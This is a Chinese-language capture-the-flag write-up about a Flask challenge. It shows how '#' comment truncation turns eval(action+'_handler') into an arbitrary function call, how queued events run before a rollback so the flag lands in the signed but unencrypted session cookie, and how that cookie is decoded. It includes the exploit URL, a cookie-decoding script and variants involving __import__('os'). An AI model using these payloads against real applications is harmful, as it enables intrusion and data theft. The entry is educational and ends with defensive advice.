---
id: ctf-web-python-eval-handler-suffix-hash-comment-arbitrary-call-flask-session-decode
title: 'Python eval 处理函数名拼接 + # 注释截断：action:trigger_event#; 让 eval(action+"_handler") 落到任意函数，事件队列先买后回滚把 flag 写进 Flask 客户端 Session Cookie 再解码'
type: scenario
domain: ctf
path: ctf/web
technique: python-eval-handler-suffix-hash-comment-arbitrary-call-session-log-exfil
tags:
- ctf
- web
- python
- flask
- eval
- injection
- comment-truncation
- event-queue
- rollback
- session-cookie
- decode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:53:03+08:00'
  notes: '已对照原文全文及图片核对：query_string 拆分 action:NAME;ARGS#ARGS，eval(action 加 _handler 或 _function 后缀)，用 # 注释截断后缀任意调用，payload 与原文一致，flag 值未抄录；无比赛名/来源；dedup 仅自身 exact，其余为 new/related 非同链；原文无受影响版本，未设 affected_versions。'
url: /docs/ctf/web/ctf-web-python-eval-handler-suffix-hash-comment-arbitrary-call-flask-session-decode/
draft: false
kb_aliases:
- eval(action+'_handler') 注入
- null
- action:xxx# 绕过后缀拼接
- trigger_event 入队
- Flask 客户端 session cookie 解码
- event loop 注入
- 无字母表外字符的 eval RCE
---

## 一句话结论

一个把 query_string 拆成 `action:NAME;ARGS#ARGS…` / `func:NAME;…` 事件、并 `eval(action + ('_handler' if is_action else '_function'))` 分发的 Flask 小游戏：字符白名单允许 `: ; #`，而 `#` 是 Python 注释符——`action:trigger_event#;…` 让 `eval('trigger_event#_handler')` 直接取到全局函数 `trigger_event`；它以 list 为参数把攻击者给的事件串批量压入 `request.event_queue`，从而按顺序先 `action:buy;7`（凭空加钻石）再 `action:get_flag;`（num_items≥5 才把 `FLAG()` 拼进 `func:show_flag;…` 事件），`func:show_flag;` 事件本身只回 “You naughty boy! ;)”，但 flag 已随 `session['log'].append(event)` 存进 Flask 客户端 Session Cookie——之后回滚报错也不影响已写入的 log，解出 Cookie（itsdangerous 签名但不加密，签名密钥不知也能读 payload）即得 flag。

## 原理

- **事件调度器**：`execute_event_loop()` 逐条取 `request.event_queue[0]`，要求 `event.startswith(('action:', 'func:'))` 且每个字符都在 `set('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_0123456789:;#')` 内；`action = get_mid_str(event, ':', ';')`（取 `:` 与 `;` 之间）、`args = get_mid_str(event, action+';').split('#')`（取 `action+';'` 之后的剩余串按 `#` 切分），`event_handler = eval(action + ('_handler' if is_action else '_function'))`，`ret_val = event_handler(args)`。
- **`#` 注释截断**：白名单包含 `#`，action 固定拼 `_handler`（或 `_function`）后缀。传 `action:trigger_event#;…` → `action='trigger_event#'` → `eval('trigger_event#_handler')` → 注释掉 `_handler`，得到函数对象 `trigger_event`；同理 `action:str#;…` 得 `str`、`action:FLAG#;…` 得 `FLAG`（但 FLAG 无参不能直接调，见下）。args 仍是 list，`trigger_event(args)` 正好接受 list。
- **`trigger_event` 把 list 全部入队**：`if type(event) == type([]): request.event_queue += event else: request.event_queue.append(event)`，同时 `session['log'].append(event)`（只留最近 5 条）。于是 `action:trigger_event#;action:buy;7#action:get_flag;` 把 `['action:buy;7', 'action:get_flag;']` 排到后面，顺序完全可控。
- **`buy` 与回滚**：`action:buy;7` → `buy_handler` 加 `num_items += 7`，然后 `trigger_event(['func:consume_point;7', 'action:view;index'])` 把 `consume_point` 排到队列末尾；`consume_point_function` 发现 `points(3) < 7` 才 `raise RollBackException` 回滚 session。但在它之前，队列里排在 `buy` 之后的 `action:get_flag;` 已先执行：`get_flag_handler` 检查 `session['num_items'] >= 5`（7≥5）成立，`trigger_event('func:show_flag;' + FLAG())` → FLAG 被拼进事件串同时写进 `session['log']`。
- **`show_flag_function` 把 flag 注释掉了**：源码 `#return flag`，只回 “You naughty boy! ;)”，但 `session['log']` 里已留下 `func:show_flag;<flag>`。异常捕获 `except RollBackException` 回滚 `num_items/points` 却不动 `log`，`session.modified = True` 后 Flask 仍把新 session（含 log）签名写入响应 Cookie。
- **Flask 客户端 session 可读**：Flask 默认 session 只签名（itsdangerous）不加密，payload 是 `base64(JSON)`（zlib 压缩时以 `.` 开头）；`base64_decode` + `zlib.decompress` + `session_json_serializer.loads` 即可读出 `session['log']` 里的 flag（不需要 secret_key）。

## 触发条件

- Python 2/3 Flask 应用把 query 参数交给 `eval(name + 固定后缀)` 做处理函数分发（或任何“字符串 + 固定后缀/前缀 → eval”模式）。
- 事件串字符白名单里允许多行/注释相关字符（`#`）或其等价物（能截断后缀拼接）。
- `eval` 的作用域可访问到能接收 list 参数并产生副作用的函数（如 `trigger_event`）。
- 前端可控逻辑把敏感数据（flag）写进 Flask session（客户端 Cookie）且响应带 `Set-Cookie`。
- Flask session 的 secret 未知不影响读取（签名非加密）；若要伪造则需密钥。

## 利用步骤

1. 读源码/下载 `serve.py`（`?action:index;True%23True` 可下载源码）：确认 `execute_event_loop` 的 `eval(action + '_handler')`、白名单含 `#`、存在 `trigger_event(event)`、`get_flag_handler` 需 `num_items>=5`、`show_flag_function` 把 flag 注释但 log 记事件、`RollBackException` 回滚。
2. 本地复现 `get_mid_str` 验证 `eval`：`event='action:str#;ARGS'` → `action='str#'` → `eval('str#_handler')` → `str`。
3. 找可调用的全局函数：`trigger_event(args)`（参数为 list）可用 `action:trigger_event#;…`。
4. 用 `trigger_event` 压入 `action:buy;7`（满足 num_items>=5 不需要真付 7 点）与 `action:get_flag;`，使 get_flag 排在 `func:consume_point;7` 回滚之前执行。
5. 发送 payload：`/?action:trigger_event%23;action:buy;7%23action:get_flag;`（`#` 编码为 `%23`；总长 < 100 字符）；响应会 `ERROR! All transactions have been cancelled` 但带 `Set-Cookie: session=...`。
6. 解 Flask session cookie：拆 `payload.timestamp.sig`，base64 解码（`. ` 前缀先 zlib 解压）→ JSON → 读 `log` 中 `func:show_flag;<FLAG>` 即 flag。

## PoC

```
http://target/d5afe1f66147e857/?action:trigger_event%23;action:buy;7%23action:get_flag;
```

```python
#!/usr/bin/env python3
import zlib
from base64 import b64decode
from flask.sessions import session_json_serializer
from itsdangerous import base64_decode

def decryption(payload):
    payload, sig = payload.rsplit(b'.', 1)
    payload, timestamp = payload.rsplit(b'.', 1)
    decompress = False
    if payload.startswith(b'.'):
        payload = payload[1:]; decompress = True
    payload = base64_decode(payload)
    if decompress:
        payload = zlib.decompress(payload)
    return session_json_serializer.loads(payload)

sessions = '.eJyNjlFLwzAAhP-K5HkP...'   # 第 5 步响应里的 Set-Cookie session 值
print(decryption(sessions.encode()))
# 输出形如: {... 'log': ['action:trigger_event#;action:buy;7#action:get_flag;',
#   ['action:buy;7', 'action:get_flag;'], ['func:consume_point;7', 'action:view;index'],
#   'func:show_flag;<FLAG>', 'action:view;index']}
```

注：PoC 按原文 payload 与解码脚本整理（cookie 串 / flag 值已省略为占位）；未在本机复跑。

## 变体与关联

- 同类 eval 表达式注入卡：[[ctf-web-python-eval-chr-concat-time-blind-whitelist]]（算数字符白名单下用 `chr()` 拼任意代码）。
- 同类 Python 格式化泄漏：[[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]（str.format 双重格式化）。
- 变体：`#` 换成 `\n`/`\r`/`"""`（若白名单允许）；无 `#` 时用 `func:` 拼 `_function`、找名以 `_function` 结尾或可被属性访问的函数；`eval` 作用域内有 `__builtins__` 时可直接 `action:__import__('os')#;…`（白名单不允许引号时可借已定义变量）；回滚前插队的思路通用（先执行副作用再触发异常回滚）。
- Flask 客户端 Cookie 读取工具：flask-unsign、flask-session-cookie-manager 等；若密钥弱还可爆破后伪造。
- 边界：白名单不允许 `#`/`:`/`;` 时本手法失效；`eval` 加了 `__builtins__` 清理或只允许字典查找；session 仅存服务端（session id cookie）时 Cookie 里读不到 log；若 `get_flag_handler` 先因 num_items 不足被回滚则需另寻顺序。

## 检测与防御

- 检测：query 中出现 `%23`（`#`）、`action:`/`func:` 非预期长度或 `trigger_event`/`eval` 等内部函数名；同请求带异常多 `#`；频率/长度超限（本例限制 100 字符）；服务端日志出现 `RollBackException` 与 `func:show_flag` 等异常事件串。
- 防御：不要用 `eval` 做处理函数分发（用显式 dict 映射 `{'view': view_handler, ...}`）；字符白名单不能代替安全分发；不要将敏感值写进客户端 session/log（或改用服务端 session、并加密 Cookie）；限制事件队列长度与嵌套；异常回滚要覆盖全部状态。
